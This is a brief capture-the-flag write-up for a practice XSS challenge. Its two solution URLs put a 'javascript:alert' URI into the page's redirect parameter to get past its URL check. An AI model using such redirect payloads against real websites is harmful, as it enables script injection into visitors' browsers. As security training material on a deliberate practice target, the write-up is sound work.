# Simple XSS challenge by Penultimate - #0

## Challenge

https://penultimate.github.io/challenges/XSS/000000-xss

![image](https://user-images.githubusercontent.com/18099289/36552634-3972b758-17f2-11e8-8771-41b83cc5ffcc.png)

## Solutions

```
https://penultimate.github.io/challenges/XSS/000000-xss?redirect=javascript:alert`https://penultimate.github.io/`

https://penultimate.github.io/challenges/XSS/000000-xss?redirect=javascript:alert(1)//https://penultimate.github.io
```